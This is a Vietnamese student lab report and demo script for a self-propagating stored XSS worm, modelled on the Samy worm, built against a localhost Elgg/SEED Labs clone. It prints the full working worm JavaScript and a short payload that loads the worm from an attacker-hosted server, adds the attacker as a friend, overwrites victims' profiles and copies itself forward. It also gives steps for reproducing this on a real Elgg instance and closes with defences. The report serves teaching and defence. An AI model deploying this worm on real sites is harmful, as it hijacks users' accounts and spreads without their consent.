# Lab Report — Mô phỏng Self-Propagation XSS Worm qua trường Brief Description

> **Học phần:** An toàn máy tính  
> **Đề tài:** Stored XSS + Self-Propagation XSS Worm trên hồ sơ người dùng, trường *Brief Description* giới hạn **250 ký tự**  
> **Ứng dụng lab:** Elgg For SEED Labs (bản rút gọn chạy localhost)  
> **Nhóm 3:** Nguyễn Đức Quang (23001927) · Nguyễn Văn Tài (23001927) · Hà Minh Quang (23001916)  
> **MSV dùng trong mã nguồn:** `23001927` (đổi hằng số `MSV` trong `webroot/x.js` và `lab/app.py` nếu nhóm dùng MSV khác)

> ⚠️ **Phạm vi an toàn.** Toàn bộ lab chạy trên `127.0.0.1`, dữ liệu nằm trong RAM, tài khoản là giả lập
> (`samy`, `alice`, `boby` / mật khẩu `seed`). Tài liệu này **không** hướng dẫn tấn công hệ thống thật.
> Phần đối chiếu thực tế chỉ nhằm chứng minh cơ chế lỗ hổng, không phải để tái hiện ngoài môi trường được phép.

---

## 0. Tóm tắt kịch bản demo (đọc nhanh trước khi quay)

| Cảnh | Thời lượng | Người thao tác | Việc làm | Kết quả cần thấy |
|---|---:|---|---|---|
| 0 | ~30 giây | Quang | Chạy `python3 lab/run_lab.py`, mở `http://127.0.0.1:5000/` | Có app cổng 5000 và worm server cổng 8000 |
| 1 | ~1 phút | Tài | Đăng nhập `samy`, dán payload vào **Brief description**, Save | Bộ đếm `48/250`; DevTools thấy thẻ `<script>` trong DOM |
| 2 | ~1 phút | Quang | Đăng nhập `alice`, mở `/profile/samy` | Network có `GET /x.js`, `POST /action/friends/add`, `POST /action/profile/edit` |
| 3 | ~40 giây | Quang | Xem hồ sơ Alice sau khi worm chạy | About me = `Tài khoản này đã bị Hack bởi 23001927` |
| 4 | ~1 phút | Minh Quang | Đăng nhập `boby`, mở `/profile/alice` | Boby cũng bị đổi About me + Brief chứa payload → tự lan truyền |
| 5 | ~40 giây | Tài | Mở `/lab/state`, chạy `python3 lab/test_lab.py`, mở `/lab/reset` | JSON xác nhận cả Alice/Boby bị nhiễm; test **27/27 PASS**; reset sạch |

**Một câu chốt cho cả demo:**

> "Samy chỉ cần chèn một con trỏ `<script src=...>` dài 48 ký tự vào Brief Description. Khi Alice xem hồ sơ Samy, trình duyệt tải `x.js` và chạy nó trong phiên Alice; worm tự kết bạn, đổi About me và chép lại chính payload vào Brief của Alice. Boby chỉ cần xem hồ sơ Alice là bị lây."

---

## 1. Chuẩn bị môi trường (Bước 0)

### 1.1. Chạy lab bằng một lệnh

```bash
cd /home/tai/Project/XSS
python3 lab/run_lab.py
```

Màn hình sẽ in:

```text
Ứng dụng (nạn nhân)   : http://localhost:5000/
Worm server (attacker): http://localhost:8000/x.js
Payload Brief description (48 ký tự):
    <script src=http://127.0.0.1:8000/x.js></script>
Tài khoản: samy / alice / boby — mật khẩu: seed
Đặt lại dữ liệu: http://localhost:5000/lab/reset
```

Nếu muốn chạy tách 2 terminal giống mô hình tấn công thật:

```bash
# Terminal 1 — ứng dụng nạn nhân
python3 lab/app.py --port 5000

# Terminal 2 — web server của attacker
python3 exploit.py --port 8000 --bind 127.0.0.1 --dir webroot
```

### 1.2. Tài khoản demo

| Tài khoản | Vai trò | GUID | Mật khẩu |
|---|---|---:|---|
| `samy` | Kẻ tấn công | 41 | `seed` |
| `alice` | Nạn nhân 1 | 42 | `seed` |
| `boby` | Nạn nhân 2 | 43 | `seed` |

Để quay video nhanh, có thể dùng shortcut lab:

```text
http://127.0.0.1:5000/lab/login/alice
http://127.0.0.1:5000/lab/login/alice?next=%2Fprofile%2Fsamy
```

### 1.3. Payload dùng trong demo

```html
<script src=http://127.0.0.1:8000/x.js></script>
```

Độ dài thực tế: **48/250 ký tự**. Payload không có dấu nháy quanh URL để tiết kiệm ký tự và để worm
tái tạo lại **nguyên văn** payload ban đầu từ `document.currentScript.src`.

| Thành phần | Số ký tự |
|---|---:|
| `<script src=` | 12 |
| `http://127.0.0.1:8000/x.js` | 26 |
| `></script>` | 10 |
| **Tổng** | **48** |

### 1.4. Mở sẵn DevTools

Trước khi quay, mở **DevTools → Network** và **Console**:

- **Network** để thấy `GET http://127.0.0.1:8000/x.js` và hai request `POST`.
- **Console** để gõ `elgg.session.user` và chứng minh worm đang chạy dưới danh nghĩa nạn nhân.
- **Elements** để chỉ ra thẻ `<script>` nằm trong vùng *Brief description*.

### 1.5. Kiểm thử nhanh trước khi quay

```bash
python3 payload/check_length.py --file payload/lab_payload.txt
python3 lab/test_lab.py
```

Kỳ vọng: payload **48/250 PASS**, bộ test **27/27 PASS**.

---

## 2. Quy trình tấn công từng bước (kịch bản quay video)

> Mỗi bước gồm: **mục tiêu → thao tác → kết quả → lời thoại mẫu → ảnh cần chụp → giải thích kỹ thuật**.
> Có thể đọc gần như nguyên văn phần *Lời thoại mẫu* khi quay.

### Bước 1 — Samy chèn payload vào Brief Description

**Mục tiêu:** Chứng minh Stored XSS xảy ra ngay ở trường nhập liệu, và payload 48 ký tự lọt giới hạn 250.

**Thao tác:**

1. Mở `http://127.0.0.1:5000/`, bấm **Đăng nhập** với tài khoản **Samy**.
2. Bấm **Edit profile**.
3. Dán payload vào ô **Brief description**:
   ```html
   <script src=http://127.0.0.1:8000/x.js></script>
   ```
4. Quan sát bộ đếm hiển thị `48/250`.
5. Bấm **Save** → quay lại hồ sơ Samy.
6. Mở **DevTools → Elements**, chỉ vào vùng *Brief description*:
   ```html
   <div class="brief"><script src=http://127.0.0.1:8000/x.js></script></div>
   ```

**Kết quả:** Payload được lưu nguyên văn; trình duyệt hiểu đây là thẻ `<script>` hợp lệ.

**Lời thoại mẫu:**

> "Trường Brief description chỉ cho 250 ký tự, nên em không nhét toàn bộ worm vào đây. Em chỉ đặt một
> con trỏ `<script src=...>` trỏ tới file `x.js` trên server của attacker. Toàn bộ mã worm nằm ở file
> ngoài, không bị giới hạn 250 ký tự. Như thầy thấy, bộ đếm báo 48 trên 250."

**Ảnh cần chụp:** Form Edit profile có payload + bộ đếm `48/250`; DevTools Elements hiển thị thẻ script
trong DOM.

**Giải thích kỹ thuật:**

- Sink nằm ở `lab/app.py:473` — `render_profile()` chèn thẳng `target['brief']` vào HTML, **không** `html.escape()`.
- Giới hạn 250 được kiểm ở client (`maxlength="250"`, `lab/app.py:502`) và server (`lab/app.py:878`).
  Payload 48 ký tự qua cả hai.
- Đây là **Stored XSS**: payload được lưu vào kho dữ liệu, không phải chỉ phản chiếu qua URL.

---

### Bước 2 — Alice mở hồ sơ của Samy

**Mục tiêu:** Chứng minh nạn nhân chỉ cần xem hồ sơ là trình duyệt tự tải và thực thi worm.

**Thao tác:**

1. Đăng xuất Samy (menu **Account → Đăng xuất**).
2. Đăng nhập **Alice**.
3. Mở hồ sơ Samy bằng một trong hai cách:
   - Gõ `samy` vào thanh **Search** rồi Enter → bấm **Xem hồ sơ**; hoặc
   - Mở trực tiếp `http://127.0.0.1:5000/profile/samy`.
4. Quan sát **DevTools → Network**:
   - `GET http://127.0.0.1:8000/x.js` — trình duyệt tải worm.
   - `POST /action/friends/add` — worm kết bạn với Samy.
   - `POST /action/profile/edit` — worm sửa hồ sơ Alice.
5. Chuyển sang **Console**, gõ `elgg.session.user` → thấy thông tin **Alice**, không phải Samy.
6. Sau khoảng 1,6 giây, trang tự chuyển về hồ sơ Alice.

**Kết quả:** Worm chạy trong origin của ứng dụng (cổng 5000), dưới phiên Alice.

**Lời thoại mẫu:**

> "Vì Samy đã lưu payload vào hồ sơ, khi Alice xem hồ sơ Samy, trình duyệt tải `x.js` và thực thi nó
> trong origin của ứng dụng. Worm đọc CSRF token mà chính trang nhúng sẵn, rồi gửi request kết bạn và
> sửa hồ sơ bằng phiên của Alice. Cookie phiên là HttpOnly nhưng trình duyệt vẫn tự gửi kèm request
> same-origin, nên HttpOnly không cứu được nạn nhân."

**Ảnh cần chụp:** Network có `GET x.js` + 2 POST; Console in thông tin session Alice.

**Giải thích kỹ thuật:**

- Thẻ `<script src>` được phép tải **cross-origin**. Khi file JS chạy, nó chạy trong **origin của trang**
  (5000), nên đọc được DOM, `elgg.security.token` và gửi request same-origin kèm cookie Alice.
- Token CSRF được nhúng ở `lab/app.py:440` qua biến `elgg.security.token`.
- Việc kiểm tra token ở server nằm tại `lab/app.py:838`; vì worm đọc đúng token từ trang nên request hợp lệ.

---

### Bước 3 — Kết quả trên hồ sơ Alice

**Mục tiêu:** Chứng minh worm đã thực hiện đủ 3 hành vi theo đề bài.

**Thao tác:**

1. Sau khi trang tự chuyển về `/profile/alice`, quan sát:
   - **Brief description**: vùng này trông trống vì nội dung là thẻ `<script>` vô hình.
   - **About me**: `Tài khoản này đã bị Hack bởi 23001927`.
2. Nếu cần, mở **DevTools → Elements** để thấy `brief` vẫn chứa payload.
3. Mở `http://127.0.0.1:5000/lab/state` để xem JSON trạng thái.

**Kết quả mong đợi:**

```json
{
  "guid": 42,
  "username": "alice",
  "brief": "<script src=http://127.0.0.1:8000/x.js></script>",
  "about": "Tài khoản này đã bị Hack bởi 23001927",
  "friends": ["samy"]
}
```

**Lời thoại mẫu:**

> "Đây là hồ sơ Alice sau khi bị lây. About me đã đổi thành 'Tài khoản này đã bị Hack bởi 23001927'.
> Brief description trông trống, nhưng thực ra nó đang chứa lại đúng payload ban đầu — đó là mầm mống
> để lây sang người tiếp theo. Alice cũng đã tự động kết bạn với Samy."

**Ảnh cần chụp:** Toàn màn hình hồ sơ Alice sau tấn công (giống ảnh minh hoạ `docs/anh.jpeg`).

---

### Bước 4 — Boby xem hồ sơ Alice: chứng minh tự lan truyền

**Mục tiêu:** Chứng minh **self-propagation**: Boby không mở hồ sơ Samy mà vẫn bị lây.

**Thao tác:**

1. Đăng xuất Alice → đăng nhập **Boby**.
2. Mở `http://127.0.0.1:5000/profile/alice` (hoặc tìm `alice` bằng Search).
3. Quan sát worm chạy dưới danh nghĩa Boby:
   - Kết bạn với Samy.
   - Đổi About me của Boby.
   - Ghi payload vào Brief của Boby.
4. Mở `http://127.0.0.1:5000/lab/state` → cả `alice` và `boby` đều có `about` bị đổi và `brief` chứa payload.

**Kết quả:** Chuỗi lây nhiễm Samy → Alice → Boby hoàn tất.

**Lời thoại mẫu:**

> "Đây là self-propagation. Boby không hề mở hồ sơ Samy, chỉ mở hồ sơ Alice — nhưng vẫn bị lây, vì
> Alice đã tự ghi payload vào Brief của mình. Chuỗi cứ thế tiếp diễn với bất kỳ ai xem hồ sơ đã nhiễm."

**Ảnh cần chụp:** Hồ sơ Boby bị đổi; trang `/lab/state` hiển thị JSON cả hai nạn nhân.

---

### Bước 5 — Kiểm chứng bằng `/lab/state`, test tự động và reset

**Mục tiêu:** Có bằng chứng khách quan, có thể kiểm tra lại, và dọn sạch môi trường.

**Thao tác:**

1. Mở `/lab/state` và chỉ ra:
   - `friends` của Alice/Boby có `samy`;
   - `about` = `Tài khoản này đã bị Hack bởi 23001927`;
   - `brief` = payload.
2. Chạy:
   ```bash
   python3 lab/test_lab.py
   ```
   Kỳ vọng: **27/27 PASS**.
3. Mở `/lab/reset` để đưa lab về trạng thái sạch.

**Lời thoại mẫu:**

> "Để chứng minh kết quả không phải 'làm màu', nhóm chạy bộ kiểm thử end-to-end: 27 trên 27 ca PASS.
> Bộ test kiểm cả việc token CSRF sai bị chặn 403, Brief quá 250 ký tự bị chặn 413, và reset xoá sạch
> dấu vết. Sau đó nhóm reset để sẵn sàng quay lại từ đầu."

**Ảnh cần chụp:** `/lab/state` JSON; terminal `27/27 PASS`; trang sau reset.

---

### Bảng tổng hợp ảnh cần chụp

| # | Ảnh | Mục đích |
|---|---|---|
| 1 | Terminal chạy `lab/run_lab.py` (2 server) | Chứng minh môi trường |
| 2 | Form Edit profile của Samy có payload + `48/250` | Bước chèn payload |
| 3 | DevTools Elements: thẻ `<script>` nằm trong Brief | Chỉ ra sink XSS |
| 4 | Network: `GET /x.js` + 2 POST | Bằng chứng worm thực thi |
| 5 | Hồ sơ Alice bị hack (giống `docs/anh.jpeg`) | Kết quả chính |
| 6 | Hồ sơ Boby bị hack | Chứng minh lan truyền |
| 7 | `/lab/state` JSON | Bằng chứng dữ liệu bị thay đổi |
| 8 | `python3 lab/test_lab.py` → 27/27 PASS | Bằng chứng kiểm thử |

---

## 3. Giải thích mã worm `webroot/x.js`

### 3.1. Mã nguồn đầy đủ

```javascript
(function () {
  "use strict";

  var ATTACKER_GUID = 41;              // guid của tài khoản tấn công "samy"
  var MSV = "23001927";                // mã sinh viên ghi vào About me
  var REDIRECT_TO_OWN_PROFILE = true;
  var REDIRECT_DELAY_MS = 1600;

  // Chống chạy lặp trong cùng một lần tải trang.
  if (window.__seedXssWormRan) return;
  window.__seedXssWormRan = true;

  var e = window.elgg;
  if (!e || !e.session || !e.session.user || !e.security || !e.security.token) {
    return;
  }

  var me = e.session.user;
  if (!me.username) return;

  // Không tấn công chính tài khoản của kẻ tấn công.
  if (me.guid === ATTACKER_GUID || me.username === "samy") return;

  var token = e.security.token.__elgg_token;
  var ts = e.security.token.__elgg_ts;
  if (!token) return;

  // Lấy đúng URL của chính file worm đang chạy để tự nhân bản.
  var current = document.currentScript;
  var src = (current && current.src) || "http://127.0.0.1:8000/x.js";
  var payload = "<script src=" + src + "></scr" + "ipt>";
  var about = "Tài khoản này đã bị Hack bởi " + MSV;

  function post(url, data) {
    var body = new URLSearchParams();
    Object.keys(data).forEach(function (key) {
      body.append(key, data[key]);
    });
    return fetch(url, {
      method: "POST",
      credentials: "same-origin", // trình duyệt vẫn tự gửi cookie phiên (HttpOnly)
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: body.toString(),
    });
  }

  // (1) Kết bạn với attacker.
  post("/action/friends/add", {
    friend: String(ATTACKER_GUID),
    __elgg_token: token,
    __elgg_ts: String(ts),
  }).catch(function () {});

  // (2)+(3) Đổi About me và ghi lại payload vào Brief description.
  post("/action/profile/edit", {
    briefdescription: payload,
    description: about,
    "accesslevel[briefdescription]": "2",
    "accesslevel[description]": "2",
    __elgg_token: token,
    __elgg_ts: String(ts),
  }).catch(function () {});

  // Tùy chọn cho buổi quay video: đưa nạn nhân về hồ sơ của chính họ.
  if (REDIRECT_TO_OWN_PROFILE && typeof setTimeout === "function") {
    try {
      var own = "/profile/" + me.username;
      if (window.location && window.location.pathname !== own) {
        setTimeout(function () {
          window.location.href = own;
        }, REDIRECT_DELAY_MS);
      }
    } catch (err) {
      /* bỏ qua */
    }
  }
})();
```

### 3.2. Giải thích từng khối

| Khối | Dòng | Việc làm | Vì sao cần |
|---|---:|---|---|
| **Cấu hình** | 27–30 | `ATTACKER_GUID`, `MSV`, cờ redirect | Tham số hóa để đổi tài khoản/MSV mà không sửa logic |
| **Guard chạy lặp** | 33–34 | `window.__seedXssWormRan` | Tránh worm chạy nhiều lần trong cùng một lần tải trang |
| **Kiểm tra môi trường Elgg** | 36–39 | Kiểm tra `window.elgg`, `session.user`, `security.token` | Nếu trang không phải Elgg hoặc thiếu token thì dừng an toàn |
| **Lấy người dùng hiện tại** | 41–42 | `me = e.session.user` | Xác định nạn nhân đang đăng nhập |
| **Guard attacker** | 45 | Bỏ qua nếu `me.guid === 41` hoặc `username === "samy"` | Không tự tấn công chính kẻ tấn công |
| **Đọc CSRF token** | 47–49 | `__elgg_token`, `__elgg_ts` | Vượt kiểm tra CSRF của ứng dụng |
| **Tự nhân bản payload** | 53–55 | `document.currentScript.src` → `payload` | Ghi lại đúng URL worm để người sau tiếp tục bị lây |
| **Nội dung About me** | 56 | Ghép `MSV` | Đúng yêu cầu đề bài |
| **Hàm `post()`** | 58–69 | `fetch` + `URLSearchParams` + `credentials: "same-origin"` | Gửi request kèm cookie phiên nạn nhân |
| **Kết bạn** | 72–76 | `POST /action/friends/add` với `friend=41` | Hành vi (1) |
| **Sửa hồ sơ + tự nhân bản** | 79–86 | `POST /action/profile/edit` với `briefdescription` + `description` | Hành vi (2) và (3) |
| **Redirect** | 90–101 | Chuyển về `/profile/<nạn nhân>` sau 1,6 giây | Tiện quan sát khi quay video; có thể tắt |

### 3.3. Giải thích chi tiết những đoạn quan trọng

#### a) Vì sao đọc được token CSRF?

Ứng dụng nhúng token vào mọi trang đã đăng nhập:

```html
<script>
var elgg = {
  session: { user: { guid: 42, username: "alice" } },
  security: { token: { __elgg_token: "...", __elgg_ts: 1700000000 } }
};
</script>
```

Vì `x.js` chạy **trong cùng origin** với trang, nó đọc được biến `elgg` này. Đây là điểm khác biệt cốt lõi
giữa XSS và CSRF thông thường: kẻ tấn công không cần "đánh cắp" token từ bên ngoài, chỉ cần đọc nó
trong trang nạn nhân.

#### b) Vì sao `document.currentScript.src` quan trọng?

Khi trình duyệt tải:

```html
<script src=http://127.0.0.1:8000/x.js></script>
```

thì bên trong `x.js`, `document.currentScript.src` chính là
`http://127.0.0.1:8000/x.js`. Worm ghép lại thành:

```html
<script src=http://127.0.0.1:8000/x.js></script>
```

Nhờ đó payload ghi vào hồ sơ nạn nhân **trùng khớp** với payload ban đầu, kể cả khi đổi IP/cổng.

#### c) Vì sao dùng `credentials: "same-origin"`?

`fetch()` mặc định thường gửi cookie same-origin, nhưng ghi rõ `credentials: "same-origin"` giúp hành vi
nhất quán giữa các trình duyệt. Cookie phiên có `HttpOnly` vẫn được trình duyệt tự đính kèm; JavaScript
không đọc được cookie nhưng vẫn gửi được request hợp lệ.

#### d) Vì sao `"</scr" + "ipt>"`?

Chuỗi đóng thẻ được tách đôi để tránh một số bộ phân tích HTML/JS hiểu nhầm là kết thúc thẻ `script`.
Cách viết này giữ nguyên giá trị chuỗi khi ghép lại: `</script>`.

#### e) Vì sao có `accesslevel[briefdescription]` và `accesslevel[description]`?

Đây là các trường phụ của form Elgg thật để đặt quyền hiển thị. Lab hiện tại bỏ qua, nhưng giữ lại để mã
gần với form Elgg thật hơn. Khi chạy trên Elgg thật, các trường này giúp request hợp lệ hơn.

### 3.4. Vì sao đoạn mã này vượt được CSRF và HttpOnly?

- **CSRF token:** worm đọc token từ chính trang (`elgg.security.token`), nên request có token đúng.
- **HttpOnly:** cờ này chỉ chặn JavaScript **đọc** `document.cookie`. Worm không cần đọc cookie; nó chạy
  same-origin và để trình duyệt tự gửi cookie phiên kèm `fetch()`.
- **SameSite:** request do worm phát ra là same-origin, nên `SameSite=Lax` không chặn.
- **Kết luận:** chỉ output encoding + CSP + kiểm soát CSRF đúng cách mới chặn được; `HttpOnly` một mình
  không đủ.

### 3.5. Đối chiếu với yêu cầu đề bài

| Yêu cầu | Cài đặt trong lab |
|---|---|
| Khai thác Stored XSS trên Brief Description | `lab/app.py:473` render raw `target['brief']` |
| Vượt giới hạn 250 ký tự | Payload link-based 48/250 |
| Dựng web server host file `.js` | `exploit.py` phục vụ `webroot/x.js` ở cổng 8000 |
| Tự kết bạn với attacker | `POST /action/friends/add` trong `x.js` |
| Đổi About me = `Tài khoản này đã bị Hack bởi <MSV>` | `POST /action/profile/edit` với `description` |
| Ghi lại payload vào Brief (self-propagation) | `briefdescription = payload`, lấy từ `currentScript.src` |

---

## 4. Chứng minh trên môi trường mô phỏng

### 4.1. Bộ kiểm thử end-to-end: 27/27 PASS

```bash
python3 lab/test_lab.py
```

Kết quả thực tế:

```text
TỔNG: 27/27 PASS
```

Bộ test kiểm tra:

- Đăng nhập, nhúng `elgg.session.user` và CSRF token;
- Search/Members tìm được người dùng;
- Lưu payload vào Brief của Samy; Brief render nguyên văn, không escape;
- Alice xem Samy → thấy payload;
- Worm kết bạn + đổi About me + tự ghi payload;
- Alice bị nhiễm đúng nội dung MSV và đúng Brief;
- Boby xem Alice → bị lây (self-propagation);
- CSRF token sai bị chặn `403`;
- Brief > 250 ký tự bị chặn `413`;
- Payload 48/250;
- Reset xoá dấu vết;
- `node --check webroot/x.js` hợp lệ;
- Logic `x.js` trong Node gửi đúng 2 request và tự nhân bản đúng payload;
- `x.js` không tự tấn công attacker.

### 4.2. Bằng chứng trình duyệt thật

Lab đã được kiểm chứng bằng **Chromium headless**: khi Alice mở profile Samy, log server ghi nhận:

```text
GET /x.js
POST /action/friends/add
POST /action/profile/edit
```

và hồ sơ Alice hiển thị đúng dòng hack. Ảnh `docs/image copy.png` là ảnh chụp hồ sơ Alice trên lab
localhost; ảnh `docs/anh.jpeg` là ảnh minh hoạ từ môi trường SEED (seed-server.com) dùng để đối chiếu.

> **Lưu ý về MSV trong ảnh:** ảnh minh hoạ có thể hiển thị MSV khác (`23001938`). Mã nguồn hiện tại dùng
> `23001927`; nếu muốn khớp ảnh, đổi hằng số `MSV` trong `webroot/x.js` và `lab/app.py` rồi chạy lại.

### 4.3. Trạng thái sau khi lây nhiễm

Mở `http://127.0.0.1:5000/lab/state`:

```json
{
  "msv": "23001927",
  "users": [
    {
      "guid": 41,
      "username": "samy",
      "brief": "<script src=http://127.0.0.1:8000/x.js></script>",
      "about": "I love JavaScript, DOM and creative profile pages.",
      "friends": ["alice", "boby"]
    },
    {
      "guid": 42,
      "username": "alice",
      "brief": "<script src=http://127.0.0.1:8000/x.js></script>",
      "about": "Tài khoản này đã bị Hack bởi 23001927",
      "friends": ["samy"]
    },
    {
      "guid": 43,
      "username": "boby",
      "brief": "<script src=http://127.0.0.1:8000/x.js></script>",
      "about": "Tài khoản này đã bị Hack bởi 23001927",
      "friends": ["samy"]
    }
  ]
}
```

---

## 5. Chứng minh cơ chế đúng với môi trường thực tế

> Mục này không nhằm hướng dẫn tấn công hệ thống thật. Mục tiêu là chứng minh **lab không phải một trò
> giả lập tùy tiện**: nó dùng đúng các nguyên lý đã được ghi nhận trong lịch sử và trong thiết kế Elgg.

### 5.1. Sự kiện thật: Samy worm trên MySpace (2005)

Sự kiện kinh điển thường được nhắc trong bài giảng là **Samy worm** — con sâu XSS do **Samy Kamkar**
phát tán trên **MySpace** năm **2005** (một số bạn có thể nhớ nhầm thành "NetSpace"; tên đúng là MySpace).

Các điểm chính đã được ghi nhận:

- MySpace lưu nội dung hồ sơ người dùng và hiển thị lại mà không kiểm soát đầy đủ → **Stored XSS**.
- Worm chạy trong trình duyệt người xem, dùng `XMLHttpRequest` để:
  - tự động kết bạn với tài khoản Samy;
  - sửa hồ sơ nạn nhân, chèn dòng *"but most of all, Samy is my hero"*;
  - **sao chép chính payload** vào hồ sơ nạn nhân.
- Nhờ bước sao chép cuối, worm **tự lan truyền**: người xem hồ sơ bị nhiễm lại tiếp tục bị lây.
- Chỉ trong **chưa đầy 24 giờ** (nhiều nguồn ghi khoảng 20 giờ), worm lây lan **hơn 1 triệu hồ sơ**.
- MySpace phải can thiệp, gỡ worm; Samy bị khoá tài khoản và vụ việc trở thành bài học bảo mật nổi tiếng.

**Bài học:** một Stored XSS có khả năng tự nhân bản có thể biến một lỗi "chỉ chèn được script" thành
sự cố lan truyền toàn hệ thống.

### 5.2. Bảng đối chiếu Samy worm ↔ lab của nhóm

| Thành phần | Samy worm (MySpace, 2005) | Lab của nhóm |
|---|---|---|
| Lỗ hổng gốc | Stored XSS trong hồ sơ | Stored XSS trong `Brief description` |
| Nơi lưu payload | Hồ sơ người dùng | Trường `brief` trong RAM |
| Cách chèn | Thẻ/script trong profile | `<script src=http://127.0.0.1:8000/x.js></script>` |
| Cách thực thi | Trình duyệt nạn nhân tải và chạy script | Trình duyệt Alice tải `x.js`, chạy same-origin |
| Tự kết bạn | `XMLHttpRequest` tới endpoint kết bạn | `fetch POST /action/friends/add` |
| Sửa hồ sơ | `XMLHttpRequest` tới endpoint sửa profile | `fetch POST /action/profile/edit` |
| Tự nhân bản | Chép payload vào profile nạn nhân | Ghi `payload` vào `briefdescription` |
| Lan truyền | Samy → hơn 1 triệu người | Samy → Alice → Boby |
| CSRF token | Đọc token/phiên trong trang | Đọc `elgg.security.token` trong trang |

### 5.3. Vì sao cơ chế này đúng trên Elgg thật?

Lab mô phỏng đúng các thành phần quyết định của Elgg/SEED Labs:

1. **Cùng sink:** hồ sơ được render từ dữ liệu người dùng; nếu không `html.escape()`/sanitize thì thẻ
   `<script>` sẽ chạy. Đây là **CWE-79** — lỗi đã được ghi nhận rộng rãi, không phụ thuộc vào lab.
2. **Cùng cơ chế trình duyệt:** thẻ `<script src="...">` được phép tải **cross-origin**; file JS chạy
   trong **origin của trang**. Đây là hành vi chuẩn của HTML/JavaScript, không phải đặc quyền của lab.
3. **Cùng mô hình phiên:** trình duyệt tự gửi cookie same-origin; `HttpOnly` không chặn việc gửi cookie.
4. **Cùng endpoint kiểu Elgg:** lab dùng `/action/friends/add`, `/action/profile/edit` và token
   `__elgg_token`/`__elgg_ts` — đúng tên và ngữ nghĩa thường thấy trong Elgg/SEED Labs.
5. **Cùng mẫu tấn công lịch sử:** Samy worm đã chứng minh trong thực tế rằng Stored XSS + request tự động
   + tự sao chép payload = worm lan truyền. Lab chỉ thay môi trường và thay trường bị chèn (Brief
   Description thay vì About me) theo yêu cầu đề bài.

**Kết luận:** Kết quả trong lab không phải "may mắn của môi trường giả lập". Nó là hệ quả tất yếu của
cùng một chuỗi: **render không encode → trình duyệt thực thi script → script đọc token và gửi request
same-origin → script tự chép payload**. Bất kỳ ứng dụng nào lặp lại chuỗi này — Elgg, MySpace hay một
mạng xã hội khác — đều có cùng lỗ hổng.

### 5.4. Nếu kiểm chứng trên Elgg thật (trong lab được phép)

Chỉ thực hiện trong máy ảo cô lập, có sự cho phép của giảng viên, với tài khoản giả lập:

1. Dựng Elgg/SEED Labs trong VM, tạo tài khoản `samy`, `alice`, `boby`.
2. Xác nhận trường **Brief Description** render nguyên văn (không escape).
3. Sửa trong `webroot/x.js`:
   - `ATTACKER_GUID` = GUID thật của `samy`;
   - `MSV` = MSV của nhóm;
   - endpoint nếu Elgg dùng đường dẫn khác.
4. Chạy `python3 exploit.py --port 8000 --bind <IP-VM>` để host `x.js`.
5. Dán payload `<script src=http://<IP-VM>:8000/x.js></script>` vào Brief của `samy`.
6. Đăng nhập `alice`, mở hồ sơ `samy`, quan sát Network và hồ sơ Alice.

> Đây là quy trình kiểm chứng **trong môi trường được phép**. Không thực hiện trên hệ thống công cộng
> hoặc tài khoản người thật.

### 5.5. Giới hạn của phần chứng minh (trung thực khoa học)

- Nhóm **chưa** tấn công một hệ thống thật ngoài Internet; mọi kết quả định lượng trong báo cáo là từ lab.
- Phần đối chiếu thực tế dựa trên: (a) hành vi chuẩn của trình duyệt, (b) thiết kế Elgg/SEED Labs, và
  (c) sự kiện Samy worm đã được ghi nhận. Đây là **chứng minh tương đương cơ chế**, không phải tuyên bố
  "đã hack thành công một trang thật".
- Nếu môi trường thật bật CSP `script-src 'self'`, output encoding hoặc sanitize đúng, worm sẽ **không**
  chạy — đó chính là các biện pháp phòng chống ở mục 6.

### 5.6. Vì sao giới hạn 250 ký tự không phải biện pháp bảo mật?

Ta không gửi quá 250 ký tự. Ta chỉ gửi **48 ký tự**, nhưng 48 ký tự đó trỏ tới một file JS dài tùy ý ở
server ngoài. Giới hạn 250 chỉ áp lên **chuỗi lưu trong hồ sơ**, không áp lên **file được tải riêng**.
Đây là điểm cốt lõi của kỹ thuật **link-based worm**: giảm kích thước "hạt giống" trong hồ sơ, còn
"toàn bộ cơ thể" con sâu nằm ở ngoài.

---

## 6. Phòng chống

| Biện pháp | Cách làm | Chống được gì |
|---|---|---|
| **Output encoding** | `html.escape()` khi render Brief/About (hoặc auto-escape của template engine) | Vô hiệu hoá thẻ `<script>` do người dùng nhập |
| **Sanitization** | Dùng DOMPurify (client) / bleach (Python) với allow-list | Loại bỏ HTML/JS nguy hiểm nhưng vẫn cho định dạng an toàn |
| **Content Security Policy** | `Content-Security-Policy: default-src 'self'; script-src 'self'` | Chặn `<script src="http://attacker...">` |
| **CSRF token + Origin/Referer** | Kiểm tra token, `Origin`, `Referer` cho request thay đổi trạng thái | Giảm CSRF khi không có XSS |
| **Cookie** | `HttpOnly; Secure; SameSite=Strict` | Giảm đánh cắp cookie và cross-site request, nhưng **không** chống XSS same-origin |
| **Giới hạn & kiểm tra server-side** | Kiểm tra độ dài/kiểu dữ liệu ở server; không tin `maxlength` client | Chống bypass form, nhưng không thay thế output encoding |

Ví dụ sửa nhanh sink trong `lab/app.py`:

```python
<div class="brief">{html.escape(target['brief'])}</div>
<div class="about">{html.escape(target['about'])}</div>
```

Khi đó payload sẽ hiển thị dưới dạng chữ `<script src=...>` thay vì chạy.

---

## 7. Checklist quay video và nộp bài

- [ ] Chạy được `python3 lab/run_lab.py` và mở được giao diện giống ảnh.
- [ ] Quay cảnh nhập payload 48/250 vào Brief description của Samy.
- [ ] Quay cảnh Alice mở hồ sơ Samy; DevTools Network có `GET /x.js` + 2 POST.
- [ ] Quay cảnh hồ sơ Alice bị đổi About me đúng MSV.
- [ ] Quay cảnh Boby mở hồ sơ Alice và bị lây (self-propagation).
- [ ] Quay cảnh `/lab/state` và `/lab/reset`.
- [ ] Chạy `python3 lab/test_lab.py` và quay kết quả 27/27 PASS.
- [ ] Video < 10 phút, có thuyết minh, nêu rõ phần nào dùng AI (Mức 2).
- [ ] Upload YouTube ở chế độ **unlisted**.
- [ ] Nộp `exploit.py`, `webroot/x.js`, slide LaTeX/PDF và link video theo form.

---

## Phụ lục A — Các endpoint của lab

| Method | Đường dẫn | Chức năng |
|---|---|---|
| GET | `/login` | Trang đăng nhập |
| POST | `/login` | Đăng nhập (`username`, `password`) |
| GET | `/logout` | Đăng xuất |
| GET | `/profile/<user>` | Hồ sơ (Brief + About) — **sink XSS** |
| GET | `/profile/<user>/edit` | Form sửa hồ sơ (chỉ chính mình) |
| POST | `/action/profile/edit` | Cập nhật Brief/About (cần CSRF token) |
| POST | `/action/friends/add` | Kết bạn (`friend=<guid>`, cần token) |
| GET | `/lab/state` | JSON trạng thái toàn bộ hồ sơ |
| GET | `/lab/reset` | Đặt lại dữ liệu |
